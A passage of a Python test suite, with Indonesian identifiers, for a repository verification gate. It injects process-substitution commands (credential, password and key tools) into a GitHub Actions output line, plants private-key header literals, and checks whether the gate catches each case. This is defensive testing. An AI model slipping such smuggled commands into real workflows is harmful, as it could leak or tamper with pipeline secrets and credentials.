                        '> >(/usr/bin/openssl sha256; cat >> "$GITHUB_OUTPUT")',
                        '/usr/bin/openssl sha256: gerbang gagal (Audit 1396)', False)

    skenario_substitusi(tmp, 'sub616',
                        '> >(setsid /bin/cat; cat >> "$GITHUB_OUTPUT")',
                        'setsid /bin/cat: gerbang gagal (Audit 1396)', False)

    skenario_substitusi(tmp, 'sub617',
                        '> >(chgpasswd; cat >> "$GITHUB_OUTPUT")',
                        'chgpasswd: gerbang gagal (Audit 1397)', False)

    skenario_substitusi(tmp, 'sub618',
                        '> >(chgpasswd berkasuji; cat >> "$GITHUB_OUTPUT")',
                        'chgpasswd berkasuji: gerbang gagal (Audit 1397)', False)

    skenario_substitusi(tmp, 'sub619',
                        '> >(pl2pm; cat >> "$GITHUB_OUTPUT")',
                        'pl2pm: gerbang gagal (Audit 1398)', False)

    skenario_substitusi(tmp, 'sub620',
                        '> >(git credential approve; cat >> "$GITHUB_OUTPUT")',
                        'git credential approve: gerbang gagal (Audit 1399)', False)

    skenario_substitusi(tmp, 'sub621',
                        '> >(git format-patch --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git format-patch --stdin: gerbang gagal (Audit 1400)', False)

    skenario_substitusi(tmp, 'sub622',
                        '> >(git add -p; cat >> "$GITHUB_OUTPUT")',
                        'git add -p: gerbang gagal (Audit 1401)', False)

    skenario_substitusi(tmp, 'sub623',
                        '> >(git clean -i; cat >> "$GITHUB_OUTPUT")',
                        'git clean -i: gerbang gagal (Audit 1401)', False)

    skenario_substitusi(tmp, 'sub624',
                        '> >(openssl sess_id; cat >> "$GITHUB_OUTPUT")',
                        'openssl sess_id: gerbang gagal (Audit 1402)', False)

    skenario_substitusi(tmp, 'sub625',
                        '> >(openssl asn1parse berkas.der; cat >> "$GITHUB_OUTPUT")',
                        'openssl asn1parse berkas.der: gerbang lolos (Audit 1402)', True)

    skenario_substitusi(tmp, 'sub626',
                        '> >(openssl req -new -key kunci.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl req -new -key kunci.pem: gerbang gagal (Audit 1403)', False)

    skenario_substitusi(tmp, 'sub627',
                        '> >(pdftoppm - hasil; cat >> "$GITHUB_OUTPUT")',
                        'pdftoppm - hasil: gerbang gagal (Audit 1404)', False)

    skenario_substitusi(tmp, 'sub628',
                        '> >(pdftocairo -png - hasil.png; cat >> "$GITHUB_OUTPUT")',
                        'pdftocairo -png - hasil.png: gerbang gagal (Audit 1404)', False)

    skenario_substitusi(tmp, 'sub629',
                        '> >(npm init; cat >> "$GITHUB_OUTPUT")',
                        'npm init: gerbang gagal (Audit 1405)', False)

    skenario_substitusi(tmp, 'sub630',
                        '> >(strings -; cat >> "$GITHUB_OUTPUT")',
                        'strings -: gerbang lolos (Audit 1406)', True)

    skenario_substitusi(tmp, 'sub631',
                        '> >(cpan -v; cat >> "$GITHUB_OUTPUT")',
                        'cpan -v: gerbang lolos (Audit 1407)', True)

    skenario_substitusi(tmp, 'sub632',
                        '> >(utmpdump -h; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump -h: gerbang lolos (Audit 1407)', True)

    skenario_substitusi(tmp, 'sub633',
                        '> >(X=/a/b cat; cat >> "$GITHUB_OUTPUT")',
                        'X=/a/b cat: gerbang gagal (Audit 1408)', False)

    skenario_substitusi(tmp, 'sub634',
                        '> >(FOO=/bin/cat; cat >> "$GITHUB_OUTPUT")',
                        'FOO=/bin/cat: gerbang lolos (Audit 1408)', True)

    skenario_substitusi(tmp, 'sub635',
                        '> >(openssl asn1parse; cat >> "$GITHUB_OUTPUT")',
                        'openssl asn1parse: gerbang gagal (Audit 1409)', False)

    skenario_substitusi(tmp, 'sub636',
                        '> >(perl -0777pe skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl -0777pe skrip.pl: gerbang gagal (Audit 1411)', False)

    skenario_substitusi(tmp, 'sub637',
                        '> >(perl -ned skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl -ned skrip.pl: gerbang lolos (Audit 1412)', True)

    skenario_substitusi(tmp, 'sub638',
                        '> >(debugfs -z; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -z: gerbang lolos (Audit 1413)', True)

    skenario_substitusi(tmp, 'sub639',
                        '> >(debugfs -f -; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -f -: gerbang gagal (Audit 1414)', False)

    skenario_substitusi(tmp, 'sub640',
                        '> >(git stash push -m -p; cat >> "$GITHUB_OUTPUT")',
                        'git stash push -m -p: gerbang lolos (Audit 1415)', True)

    skenario_substitusi(tmp, 'sub641',
                        '> >(git add -- -patch; cat >> "$GITHUB_OUTPUT")',
                        'git add -- -patch: gerbang lolos (Audit 1415)', True)

    skenario_substitusi(tmp, 'sub642',
                        '> >(git format-patch --output-directory --stdin HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git format-patch --output-directory --stdin HEAD: gerbang lolos (Audit 1416)', True)

    skenario_substitusi(tmp, 'sub643',
                        '> >(openssl asn1parse -length 100; cat >> "$GITHUB_OUTPUT")',
                        'openssl asn1parse -length 100: gerbang gagal (Audit 1417)', False)

    skenario_substitusi(tmp, 'sub644',
                        '> >(openssl sess_id -context abc; cat >> "$GITHUB_OUTPUT")',
                        'openssl sess_id -context abc: gerbang gagal (Audit 1418)', False)

    skenario_substitusi(tmp, 'sub645',
                        '> >(openssl req -text -noout; cat >> "$GITHUB_OUTPUT")',
                        'openssl req -text -noout: gerbang gagal (Audit 1419)', False)

    skenario_substitusi(tmp, 'sub646',
                        '> >(pdftoppm -scale-to 800 - hasil; cat >> "$GITHUB_OUTPUT")',
                        'pdftoppm -scale-to 800 - hasil: gerbang gagal (Audit 1420)', False)

    skenario_substitusi(tmp, 'sub647',
                        '> >(npm --loglevel warn init; cat >> "$GITHUB_OUTPUT")',
                        'npm --loglevel warn init: gerbang gagal (Audit 1421)', False)

    skenario_substitusi(tmp, 'sub3233',
                        '> >(npm --omit dev init; cat >> "$GITHUB_OUTPUT")',
                        'npm --omit dev init: nilai ditelan, init interaktif: gerbang gagal (Audit 3233)', False)

    skenario_substitusi(tmp, 'sub3233b',
                        '> >(npm --auth-type legacy init; cat >> "$GITHUB_OUTPUT")',
                        'npm --auth-type legacy init: gerbang gagal (Audit 3233)', False)

    skenario_substitusi(tmp, 'sub3233c',
                        '> >(npm --script-shell /bin/sh init; cat >> "$GITHUB_OUTPUT")',
                        'npm --script-shell init: gerbang gagal (Audit 3233)', False)

    skenario_substitusi(tmp, 'sub3233d',
                        '> >(npm --viewer browser init; cat >> "$GITHUB_OUTPUT")',
                        'npm --viewer browser init: gerbang gagal (Audit 3233)', False)

    skenario_substitusi(tmp, 'sub3233e',
                        '> >(npm --auth-type legacy login; cat >> "$GITHUB_OUTPUT")',
                        'npm --auth-type legacy login: prompt klasik: gerbang gagal (Audit 3233)', False)

    skenario_substitusi(tmp, 'sub3233f',
                        '> >(npm --omit dev install -; cat >> "$GITHUB_OUTPUT")',
                        "npm install '-' adalah paket registry, bukan stdin: gerbang lolos (Audit 3233)", True)

    skenario_substitusi(tmp, 'sub648',
                        '> >(python3 -m gzip berkas.gz -; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m gzip berkas.gz -: gerbang gagal (Audit 1422)', False)

    skenario_substitusi(tmp, 'sub649',
                        '> >(pl2pm -v; cat >> "$GITHUB_OUTPUT")',
                        'pl2pm -v: gerbang lolos (Audit 1423)', True)

    skenario_substitusi(tmp, 'sub650',
                        '> >(gh --hostname --with-token auth login; cat >> "$GITHUB_OUTPUT")',
                        'gh --hostname --with-token auth login: gerbang lolos (Audit 1424)', True)

    skenario_substitusi(tmp, 'sub651',
                        '> >(pinentry; cat >> "$GITHUB_OUTPUT")',
                        'pinentry: gerbang gagal (Audit 1425)', False)

    skenario_substitusi(tmp, 'sub652',
                        '> >(dirmngr; cat >> "$GITHUB_OUTPUT")',
                        'dirmngr: gerbang gagal (Audit 1426)', False)

    skenario_substitusi(tmp, 'sub653',
                        '> >(gpg-connect-agent; cat >> "$GITHUB_OUTPUT")',
                        'gpg-connect-agent: gerbang gagal (Audit 1427)', False)

    skenario_substitusi(tmp, 'sub654',
                        '> >(gpgsm --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm --decrypt: gerbang gagal (Audit 1428)', False)

    skenario_substitusi(tmp, 'sub655',
                        '> >(derdump; cat >> "$GITHUB_OUTPUT")',
                        'derdump: gerbang gagal (Audit 1429)', False)

    skenario_substitusi(tmp, 'sub656',
                        '> >(certutil -A -n nama -t ,, -d db; cat >> "$GITHUB_OUTPUT")',
                        'certutil -A -n nama -t ,, -d db: gerbang gagal (Audit 1430)', False)

    skenario_substitusi(tmp, 'sub657',
                        '> >(cmsutil -D; cat >> "$GITHUB_OUTPUT")',
                        'cmsutil -D: gerbang gagal (Audit 1431)', False)

    skenario_substitusi(tmp, 'sub658',
                        '> >(openssl ts -query; cat >> "$GITHUB_OUTPUT")',
                        'openssl ts -query: gerbang gagal (Audit 1432)', False)

    skenario_substitusi(tmp, 'sub659',
                        '> >(openssl ca -in -; cat >> "$GITHUB_OUTPUT")',
                        'openssl ca -in -: gerbang gagal (Audit 1433)', False)

    skenario_substitusi(tmp, 'sub660',
                        '> >(git fmt-merge-msg; cat >> "$GITHUB_OUTPUT")',
                        'git fmt-merge-msg: gerbang gagal (Audit 1434)', False)

    skenario_substitusi(tmp, 'sub661',
                        '> >(apt-key add -; cat >> "$GITHUB_OUTPUT")',
                        'apt-key add -: gerbang gagal (Audit 1435)', False)

    skenario_substitusi(tmp, 'sub662',
                        '> >(git fmt-merge-msg -m judul; cat >> "$GITHUB_OUTPUT")',
                        'git fmt-merge-msg -m judul: gerbang gagal (Audit 1441)', False)

    skenario_substitusi(tmp, 'sub663',
                        '> >(git fmt-merge-msg -F -; cat >> "$GITHUB_OUTPUT")',
                        'git fmt-merge-msg -F -: gerbang gagal (Audit 1442)', False)

    skenario_substitusi(tmp, 'sub664',
                        '> >(openssl asn1parse -item ASN1_OCTET_STRING; cat >> "$GITHUB_OUTPUT")',
                        'openssl asn1parse -item: gerbang gagal (Audit 1443)', False)

    skenario_substitusi(tmp, 'sub665',
                        '> >(openssl ts -query -data -; cat >> "$GITHUB_OUTPUT")',
                        'openssl ts -query -data -: gerbang gagal (Audit 1444)', False)

    skenario_substitusi(tmp, 'sub666',
                        '> >(npm --init-module /tmp/modul.js init; cat >> "$GITHUB_OUTPUT")',
                        'npm --init-module init: gerbang gagal (Audit 1445)', False)

    skenario_substitusi(tmp, 'sub667',
                        '> >(gpgsm --decrypt --cipher-algo AES256; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm --decrypt --cipher-algo: gerbang gagal (Audit 1446)', False)

    skenario_substitusi(tmp, 'sub668',
                        '> >(cmsutil -D -p -i; cat >> "$GITHUB_OUTPUT")',
                        'cmsutil -D -p -i: gerbang gagal (Audit 1447)', False)

    skenario_substitusi(tmp, 'sub669',
                        '> >(pdftoppm -aa yes - hasil; cat >> "$GITHUB_OUTPUT")',
                        'pdftoppm -aa yes - hasil: gerbang gagal (Audit 1448)', False)

    skenario_substitusi(tmp, 'sub670',
                        '> >(git format-patch --start-number --stdin HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git format-patch --start-number --stdin: gerbang lolos (Audit 1449)', True)

    sub671 = klon(tmp, "sub671")
    berkas_gerbang671 = os.path.join(
        sub671, "tools", "verifikasi-patch.py")
    with open(berkas_gerbang671, encoding="utf-8") as f:
        isi_gerbang671 = f.read()
    isi_baru671 = isi_gerbang671.replace(
            '"status_on", "hero_start",', '"status_on",', 1)
    assert isi_baru671 != isi_gerbang671, \
        "suntikan gerbang671 tidak menembak"
    with open(berkas_gerbang671, "w", encoding="utf-8") as f:
        f.write(isi_baru671)
    rc, out = jalan(sub671, [sys.executable, GERBANG, "--semua"])
    periksa("pengecualian paritas malam dicabut satu: "
            "gerbang gagal (Audit 1491)",
            rc != 0 and rc != 124 and "hero_start" in out)
    shutil.rmtree(sub671, ignore_errors=True)
    sub672 = klon(tmp, "sub672")
    berkas_warna672 = os.path.join(
        sub672, "app", "src", "main", "res", "values-night",
        "colors.xml")
    with open(berkas_warna672, encoding="utf-8") as f:
        isi_warna672 = f.read()
    isi_baru672 = "".join(
        b for b in isi_warna672.splitlines(keepends=True)
        if 'name="status_off"' not in b)
    assert isi_baru672 != isi_warna672, \
        "suntikan warna672 tidak menembak"
    with open(berkas_warna672, "w", encoding="utf-8") as f:
        f.write(isi_baru672)
    rc, out = jalan(sub672, [sys.executable, GERBANG, "--semua"])
    periksa("warna tak terkecuali absen di malam: "
            "gerbang gagal (Audit 1491)",
            rc != 0 and rc != 124 and "status_off" in out)
    shutil.rmtree(sub672, ignore_errors=True)
    skenario_substitusi(tmp, 'sub673',
                        '> >(openssl pkeyparam; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkeyparam telanjang menguras stdin: gerbang gagal (Audit 1495)', False)

    skenario_substitusi(tmp, 'sub674',
                        '> >(openssl mac -macopt key:x -digest SHA256 HMAC; cat >> "$GITHUB_OUTPUT")',
                        'openssl mac tanpa -in menguras stdin: gerbang gagal (Audit 1496)', False)

    skenario_substitusi(tmp, 'sub675',
                        '> >(openssl ts -query -data data.bin -data -; cat >> "$GITHUB_OUTPUT")',
                        'openssl ts -data terakhir - menguras stdin: gerbang gagal (Audit 1497)', False)

    skenario_substitusi(tmp, 'sub676',
                        '> >(pdftocairo -antialias best -png - out; cat >> "$GITHUB_OUTPUT")',
                        'pdftocairo -antialias bernilai: operand - adalah stdin: gerbang gagal (Audit 1498)', False)

    skenario_substitusi(tmp, 'sub677',
                        '> >(openssl sess_id -item FOO; cat >> "$GITHUB_OUTPUT")',
                        'openssl sess_id -item adalah galat usage, bukan stdin: gerbang lolos (Audit 1499)', True)

    skenario_substitusi(tmp, 'sub678',
                        '> >(cmsutil -D -d sql:db -i -; cat >> "$GITHUB_OUTPUT")',
                        'cmsutil -i - adalah nama berkas harfiah, bukan stdin: gerbang lolos (Audit 1500)', True)

    skenario_substitusi(tmp, 'sub679',
                        '> >(openssl enc -aes-256-cbc -in - -in data.bin -pass pass:x; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -in terakhir berkas, bukan stdin: gerbang lolos (Audit 1501)', True)

    skenario_substitusi(tmp, 'sub680',
                        '> >(git commit -m -F -; cat >> "$GITHUB_OUTPUT")',
                        'git commit -m -F -: -F adalah nilai -m, bukan berkas stdin: gerbang lolos (Audit 1502)', True)

    skenario_substitusi(tmp, 'sub681',
                        '> >(git format-patch --signature --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git format-patch --signature menelan --stdin sebagai nilai: gerbang lolos (Audit 1503)', True)

    skenario_substitusi(tmp, 'sub682',
                        '> >(gpgsm --options --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm --options --decrypt: --decrypt adalah nilai opsi: gerbang lolos (Audit 1504)', True)

    sub683 = klon(tmp, "sub683")
    berkas_warna683 = os.path.join(
        sub683, "app", "src", "main", "res", "values-night",
        "colors.xml")
    with open(berkas_warna683, encoding="utf-8") as f:
        isi_warna683 = f.read()
    isi_baru683 = isi_warna683.replace(
            "</resources>",
            '    <color name="warna_khusus_malam88">#FF000000</color>\n'
            "</resources>", 1)
    assert isi_baru683 != isi_warna683, \
        "suntikan warna683 tidak menembak"
    with open(berkas_warna683, "w", encoding="utf-8") as f:
        f.write(isi_baru683)
    rc, out = jalan(sub683, [sys.executable, GERBANG, "--semua"])
    periksa("warna hanya ada di malam (arah malam-siang): "
            "gerbang gagal (Audit 1507)",
            rc != 0 and rc != 124 and "warna_khusus_malam88" in out)
    shutil.rmtree(sub683, ignore_errors=True)
    skenario_substitusi(tmp, 'sub684',
                        '> >(openssl spkac; cat >> "$GITHUB_OUTPUT")',
                        'openssl spkac telanjang menguras stdin: gerbang gagal (Audit 1520)', False)

    skenario_substitusi(tmp, 'sub685',
                        '> >(openssl verify -vfyopt nama; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify -vfyopt bernilai: tanpa operand membaca stdin: gerbang gagal (Audit 1521)', False)

    skenario_substitusi(tmp, 'sub686',
                        '> >(git commit -aF -; cat >> "$GITHUB_OUTPUT")',
                        'git commit -aF -: -F di bundel membaca pesan dari stdin: gerbang gagal (Audit 1522)', False)

    skenario_substitusi(tmp, 'sub687',
                        '> >(openssl storeutl /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'openssl storeutl operand /dev/stdin membaca stdin: gerbang gagal (Audit 1523)', False)

    skenario_substitusi(tmp, 'sub688',
                        '> >(git commit --cleanup -F -; cat >> "$GITHUB_OUTPUT")',
                        'git commit --cleanup -F -: -F adalah nilai --cleanup: gerbang lolos (Audit 1524)', True)

    skenario_substitusi(tmp, 'sub689',
                        '> >(gpgsm --log-file --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm --log-file --decrypt: --decrypt adalah nilai opsi: gerbang lolos (Audit 1525)', True)

    skenario_substitusi(tmp, 'sub690',
                        '> >(git commit -s -F -; cat >> "$GITHUB_OUTPUT")',
                        'git commit -s -F -: -s bendera tanpa nilai di commit: gerbang gagal (Audit 1535)', False)

    skenario_substitusi(tmp, 'sub691',
                        '> >(gpgsm --pinentry-mode loopback --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm --pinentry-mode bernilai: --decrypt tak tertelan sebagai nilai maupun tertekan operand: gerbang gagal (Audit 1545)', False)

    skenario_substitusi(tmp, 'sub692',
                        '> >(openssl storeutl file:///dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'storeutl URI file:// ke /dev/stdin dinilai membaca stdin: gerbang gagal (Audit 1546)', False)

    skenario_substitusi(tmp, 'sub693',
                        '> >(openssl aes-256-cbc -pass pass:uji12152; cat >> "$GITHUB_OUTPUT")',
                        'perintah openssl nama-cipher (aes-256-cbc) dinilai membaca stdin: gerbang gagal (Audit 1548)', False)

    skenario_substitusi(tmp, 'sub694',
                        '> >(gpg --batch --pinentry-mode loopback --passphrase uji12152 --s2k-mode 3 -c; cat >> "$GITHUB_OUTPUT")',
                        'gpg opsi --s2k-mode bernilai: gerbang gagal (Audit 1549)', False)

    skenario_substitusi(tmp, 'sub695',
                        '> >(gpgsm --debug 1024 --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm opsi --debug bernilai: gerbang gagal (Audit 1550)', False)

    skenario_substitusi(tmp, 'sub696',
                        '> >(openssl storeutl file:/dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'storeutl URI file: satu garis miring dinilai membaca stdin: gerbang gagal (Audit 1551)', False)

    skenario_substitusi(tmp, 'sub697',
                        '> >(openssl AES-256-CBC -pass pass:uji; cat >> "$GITHUB_OUTPUT")',
                        'openssl nama cipher kapital (AES-256-CBC) dinilai membaca stdin: gerbang gagal (Audit 1561)', False)

    skenario_substitusi(tmp, 'sub698',
                        '> >(openssl SHA256; cat >> "$GITHUB_OUTPUT")',
                        'openssl nama digest kapital (SHA256) dinilai membaca stdin: gerbang gagal (Audit 1561)', False)

    skenario_substitusi(tmp, 'sub699',
                        '> >(gpg --batch --pinentry-mode loopback --passphrase uji1562 --options opsi.txt --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg opsi --options bernilai: gerbang gagal (Audit 1562)', False)

    skenario_substitusi(tmp, 'sub700',
                        '> >(gpg --encrypt-to Uji92 -r Uji92 -e; cat >> "$GITHUB_OUTPUT")',
                        'gpg opsi --encrypt-to bernilai: gerbang gagal (Audit 1562)', False)

    skenario_substitusi(tmp, 'sub701',
                        '> >(gpg --batch --pinentry-mode loopback --passphrase uji1562 -z 3 --clearsign; cat >> "$GITHUB_OUTPUT")',
                        'gpg opsi pendek -z bernilai terpisah: gerbang gagal (Audit 1562)', False)

    skenario_substitusi(tmp, 'sub702',
                        '> >(gpgsm --debug-wait 0 --decrypt; cat >> "$GITHUB_OUTPUT")',
                        'gpgsm opsi --debug-wait bernilai: gerbang gagal (Audit 1563)', False)

    skenario_substitusi(tmp, 'sub703',
                        '> >(openssl storeutl file:////dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'storeutl URI miring ganda dinilai membaca stdin: gerbang gagal (Audit 1564)', False)

    skenario_substitusi(tmp, 'sub704',
                        '> >(openssl storeutl file://example.com/dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'storeutl URI host asing BUKAN stdin: gerbang tetap lolos (Audit 1564)', True)

    sub705 = klon(tmp, "sub705")
    berkas_aksi705 = os.path.join(
        sub705, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi705, encoding="utf-8") as f:
        isi_aksi705 = f.read()
    isi_baru705 = isi_aksi705 + (
        "\n# contoh: -----BEGIN OPENSSH PRIVATE "
        "KEY-----\n")
    assert isi_baru705 != isi_aksi705, \
        "tambahan aksi705 tidak menembak"
    with open(berkas_aksi705, "w", encoding="utf-8") as f:
        f.write(isi_baru705)
    rc, out = jalan(sub705, [sys.executable, GERBANG, "--semua"])
    periksa("literal header kunci utuh di baris baru: gerbang gagal (Audit 1571)",
            rc != 0 and rc != 124 and "literal header kunci" in out)
    shutil.rmtree(sub705, ignore_errors=True)
    sub706 = klon(tmp, "sub706")
    berkas_aksi706 = os.path.join(
        sub706, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi706, encoding="utf-8") as f:
        isi_aksi706 = f.read()
    isi_baru706 = isi_aksi706 + (
        "\n# contoh rakitan: \"-----BEGIN OPENSSH PRIVATE \" "
        "\"KEY-----\"\n")
    assert isi_baru706 != isi_aksi706, \
        "tambahan aksi706 tidak menembak"
    with open(berkas_aksi706, "w", encoding="utf-8") as f:
        f.write(isi_baru706)
    rc, out = jalan(sub706, [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("header terbelah dua literal di baris baru: gerbang tetap lolos (Audit 1571)",
            rc == 0)
    shutil.rmtree(sub706, ignore_errors=True)
    sub707 = klon(tmp, "sub707")
    berkas_aksi707 = os.path.join(
        sub707, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi707, encoding="utf-8") as f:
        isi_aksi707 = f.read()
    isi_baru707 = isi_aksi707 + (
        "\n# contoh: -----BEGIN PGP PRIVATE "
        "KEY BLOCK-----\n")
    assert isi_baru707 != isi_aksi707, \
        "tambahan aksi707 tidak menembak"
    with open(berkas_aksi707, "w", encoding="utf-8") as f:
        f.write(isi_baru707)
    rc, out = jalan(sub707, [sys.executable, GERBANG, "--semua"])
    periksa("blok PGP PRIVATE KEY BLOCK utuh: gerbang gagal (Audit 1578)",
            rc != 0 and rc != 124 and "literal header kunci" in out)
    shutil.rmtree(sub707, ignore_errors=True)

    sub708 = klon(tmp, "sub708")
    berkas_aksi708 = os.path.join(
        sub708, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi708, encoding="utf-8") as f:
        isi_aksi708 = f.read()
    isi_baru708 = isi_aksi708 + (
        "\n# contoh: -----begin private "
        "key-----\n")
    assert isi_baru708 != isi_aksi708, \
        "tambahan aksi708 tidak menembak"
    with open(berkas_aksi708, "w", encoding="utf-8") as f:
        f.write(isi_baru708)
    rc, out = jalan(sub708, [sys.executable, GERBANG, "--semua"])
    periksa("header kunci huruf kecil utuh: gerbang gagal (Audit 1578)",
            rc != 0 and rc != 124 and "literal header kunci" in out)
    shutil.rmtree(sub708, ignore_errors=True)

    sub709 = klon(tmp, "sub709")
    berkas_aksi709 = os.path.join(
        sub709, ".github", "actions", "resolve-vw", "action.yml")
    with open(berkas_aksi709, encoding="utf-8") as f:
        isi_aksi709 = f.read()
    isi_baru709 = isi_aksi709 + (
        "\n# contoh: -----BEGIN FOO-BAR PRIVATE "
        "KEY-----\n")
    assert isi_baru709 != isi_aksi709, \
        "tambahan aksi709 tidak menembak"
    with open(berkas_aksi709, "w", encoding="utf-8") as f:
        f.write(isi_baru709)
    rc, out = jalan(sub709, [sys.executable, GERBANG, "--semua"])
    periksa("label header berstrip utuh: gerbang gagal (Audit 1578)",
            rc != 0 and rc != 124 and "literal header kunci" in out)
    shutil.rmtree(sub709, ignore_errors=True)
    sub710 = klon(tmp, "sub710")
    with open(os.path.join(sub710, "uji-biner710.png"),
              "wb") as f:
        f.write(b"\x89PNG\r\n\x1a\n" + b"\x00" * 32
           + b"-----BEGIN PRIVATE " b"KEY-----\n"
           b"QUJD\n"
           b"-----END PRIVATE " b"KEY-----\n")
    git(sub710, "add", "-A")
    git(sub710, "commit", "-q", "-m", "tanam biner uji")
    rc, out = jalan(sub710, [sys.executable, GERBANG, "--semua"])
    periksa("blok kunci utuh di dalam PNG: gerbang gagal (Audit 1579)",
            rc != 0 and rc != 124 and "Berkas biner memuat" in out)
    shutil.rmtree(sub710, ignore_errors=True)

    sub711 = klon(tmp, "sub711")
    with open(os.path.join(sub711, "uji-biner711.png"),
              "wb") as f:
        f.write(b"\x89PNG\r\n\x1a\n" + b"\x00" * 64)
    git(sub711, "add", "-A")
    git(sub711, "commit", "-q", "-m", "tanam biner uji")
    rc, out = jalan(sub711, [sys.executable, GERBANG, "--semua"])
    periksa("PNG bersih tanpa blok kunci: gerbang lolos (Audit 1579)",
            rc == 0)
    shutil.rmtree(sub711, ignore_errors=True)
    skenario_substitusi(tmp, 'sub712',
                        '> >(openssl sha3-256; cat >> "$GITHUB_OUTPUT")',
                        'openssl sha3-256 di substitusi proses: gerbang gagal (Audit 1580)', False)

    skenario_substitusi(tmp, 'sub713',
                        '> >(openssl dgst -verify kunci.pub -signature tanda.bin; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst -signature di substitusi proses: gerbang gagal (Audit 1581)', False)

    skenario_substitusi(tmp, 'sub714',
                        '> >(openssl enc -aes-256-cbc -pass pass:uji -out -in; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -out -in: gerbang gagal (Audit 1582)', False)

    sub715 = klon(tmp, "sub715")
    berkas_aksi715 = os.path.join(
        sub715, ".github", "actions", "resolve-vw",
        "action.yml")
    with open(berkas_aksi715, encoding="utf-8") as f:
        isi_aksi715 = f.read()
    baris_aksi715 = [b for b in isi_aksi715.splitlines()
                      if "tag_mentah" in b and "GITHUB_OUTPUT" in b][0]
    isi_baru715 = isi_aksi715.replace(
            baris_aksi715,
            baris_aksi715.replace(
                '>> "$GITHUB_OUTPUT"',
                "> >(openssl aes-256-cbc -ciphers; cat >> \"$GITHUB_OUTPUT\")"), 1)
    assert isi_baru715 != isi_aksi715, \
        "suntikan aksi715 tidak menembak"
    with open(berkas_aksi715, "w", encoding="utf-8") as f:
        f.write(isi_baru715)
    rc, out = jalan(sub715,
                    [sys.executable, GERBANG, "--hanya-workflow"])
    periksa("openssl aes-256-cbc -ciphers: gerbang lolos (Audit 1583)", rc == 0)
    shutil.rmtree(sub715, ignore_errors=True)

    kurungjava = klon(tmp, "kurungjava")
    berkas_kj = os.path.join(
        kurungjava, "app", "src", "main", "java", "com", "tasirin",
        "vaultwardenhost", "PinGate.java")
    with open(berkas_kj, "a", encoding="utf-8") as f:
        f.write("\nclass UjiKurungRusak { int y = )()(; }\n")
    rc, out = jalan(kurungjava, [sys.executable, GERBANG, "--semua"])
    periksa("kurung urutan rusak seimbang-neto di .java: gerbang gagal (Audit 2918)",
            rc != 0 and rc != 124 and "urutannya rusak" in out)
    shutil.rmtree(kurungjava, ignore_errors=True)

    indukstyle = klon(tmp, "indukstyle")
    berkas_is = os.path.join(
        indukstyle, "app", "src", "main", "res", "values", "styles.xml")
    with open(berkas_is, "a", encoding="utf-8") as f:
        f.write('\n<style name="GayaUji2919" parent="TidakAdaSamaSekali2919" />\n')
    rc, out = jalan(indukstyle, [sys.executable, GERBANG, "--semua"])
    periksa("parent style telanjang yatim: gerbang gagal (Audit 2919)",
            rc != 0 and rc != 124 and "TidakAdaSamaSekali2919" in out)
    shutil.rmtree(indukstyle, ignore_errors=True)

    hapusuji = klon(tmp, "hapusuji")
    berkas_hu = os.path.join(
        hapusuji, "app", "src", "test", "java", "com", "tasirin",
        "vaultwardenhost", "TgBotTest.java")
    with open(berkas_hu, "a", encoding="utf-8") as f:
        f.write("\n// PinGateTest\n")
    git(hapusuji, "rm", "-q", os.path.join(
        "app", "src", "test", "java", "com", "tasirin",
        "vaultwardenhost", "PinGateTest.java"))
    git(hapusuji, "add", "-A")
    rc, out = jalan(hapusuji, [sys.executable, GERBANG])
    periksa("berkas uji dihapus tapi masih disebut: gerbang gagal (Audit 2921)",
            rc != 0 and rc != 124 and "PinGateTest" in out and "masih disebut" in out)
    shutil.rmtree(hapusuji, ignore_errors=True)

    berkasbesar = klon(tmp, "berkasbesar")
    with open(os.path.join(berkasbesar, "catatan-besar.txt"), "w",
              encoding="utf-8") as f:
        f.write("x" * 1_200_000)
    rc, out = jalan(berkasbesar, [sys.executable, GERBANG, "--semua"])
    periksa("berkas teks >1 MB: gerbang gagal (Audit 2920)",
            rc != 0 and rc != 124 and "catatan-besar.txt" in out)
    shutil.rmtree(berkasbesar, ignore_errors=True)

    varianenv = klon(tmp, "varianenv")
    with open(os.path.join(varianenv, "config.env"), "w",
              encoding="utf-8") as f:
        f.write("TOKEN=contoh\n")
    rc, out = jalan(varianenv, [sys.executable, GERBANG, "--semua"])
    periksa("varian nama config.env: gerbang gagal (Audit 2920)",
            rc != 0 and rc != 124 and "config.env" in out)
    shutil.rmtree(varianenv, ignore_errors=True)

    kurungkts = klon(tmp, "kurungkts")
    berkas_kk = os.path.join(kurungkts, "build.gradle.kts")
    with open(berkas_kk, "a", encoding="utf-8") as f:
        f.write("\nval ujiKurung = )()(\n")
    rc, out = jalan(kurungkts, [sys.executable, GERBANG, "--semua"])
    periksa("kurung urutan rusak di .kts: gerbang gagal (Audit 2918)",
            rc != 0 and rc != 124 and "urutannya rusak" in out)
